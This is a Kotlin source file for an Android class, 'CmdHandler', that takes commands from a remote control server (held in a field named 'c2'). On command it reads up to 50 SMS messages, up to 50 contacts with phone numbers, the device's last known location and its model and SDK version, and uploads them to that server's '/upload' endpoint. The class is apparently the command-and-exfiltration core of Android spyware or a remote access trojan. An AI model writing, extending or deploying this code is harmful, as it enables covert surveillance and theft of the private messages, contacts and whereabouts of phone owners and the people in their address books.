package com.example.svc

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.location.LocationManager
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.core.content.ContextCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class CmdHandler(
    private val ctx: Context,
    private val http: OkHttpClient,
    private val json: MediaType,
    private val c2: String,
    private val deviceId: String
) {
    fun handle(raw: String) {
        val cmd = runCatching { JSONObject(raw).optString("cmd") }.getOrNull() ?: return
        when (cmd) {
            "sms"      -> upload("sms",      dumpSms())
            "contacts" -> upload("contacts", dumpContacts())
            "location" -> upload("location", dumpLocation())
            "device"   -> upload("device",   dumpDevice())
            else       -> {}
        }
    }

    private fun upload(type: String, payload: JSONArray) {
        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("type", type)
            put("data", payload)
        }
        val req = Request.Builder().url("$c2/upload").post(body.toString().toRequestBody(json)).build()
        runCatching { http.newCall(req).execute().close() }
    }

    private fun dumpSms(): JSONArray {
        val out = JSONArray()
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            return out.put(JSONObject().put("ERROR", "SMS Permission Denied"))
        }
        try {
            val c = ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY),
                null, null, "${Telephony.Sms.DATE} DESC"
            )
            if (c == null) return out.put(JSONObject().put("ERROR", "SMS Cursor Null"))
            c.use {
                if (it.count == 0) out.put(JSONObject().put("INFO", "SMS Box is Empty"))
                while (it.moveToNext() && out.length() < 50) {
                    out.put(JSONObject().apply {
                        put("from", it.getString(0) ?: "Unknown")
                        put("body", it.getString(1) ?: "Empty")
                    })
                }
            }
        } catch (e: Exception) {
            out.put(JSONObject().put("ERROR", e.message ?: "Unknown SMS Error"))
        }
        return out
    }

    private fun dumpContacts(): JSONArray {
        val out = JSONArray()
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return out.put(JSONObject().put("ERROR", "Contacts Permission Denied"))
        }
        try {
            val c = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER),
                null, null, null
            )
            if (c == null) return out.put(JSONObject().put("ERROR", "Contacts Cursor Null"))
            c.use {
                if (it.count == 0) out.put(JSONObject().put("INFO", "Contacts is Empty"))
                while (it.moveToNext() && out.length() < 50) {
                    out.put(JSONObject().apply {
                        put("name", it.getString(0) ?: "No Name")
                        put("phone", it.getString(1) ?: "No Number")
                    })
                }
            }
        } catch (e: Exception) {
            out.put(JSONObject().put("ERROR", e.message ?: "Unknown Contacts Error"))
        }
        return out
    }

    private fun dumpLocation(): JSONArray {
        val out = JSONArray()
        if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            return out.put(JSONObject().put("ERROR", "Location Permission Denied"))
        }
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var loc: android.location.Location? = null
        try {
            loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) 
                ?: lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
        } catch (e: Exception) {}

        if (loc == null) {
            return out.put(JSONObject().put("ERROR", "No Last Known Location (GPS Off or No Signal)"))
        }

        out.put(JSONObject().apply {
            put("lat", loc.latitude)
            put("lon", loc.longitude)
            put("acc", loc.accuracy)
        })
        return out
    }

    private fun dumpDevice(): JSONArray {
        return JSONArray().put(JSONObject().apply {
            put("sdk", android.os.Build.VERSION.SDK_INT)
            put("model", android.os.Build.MODEL)
        })
    }
}
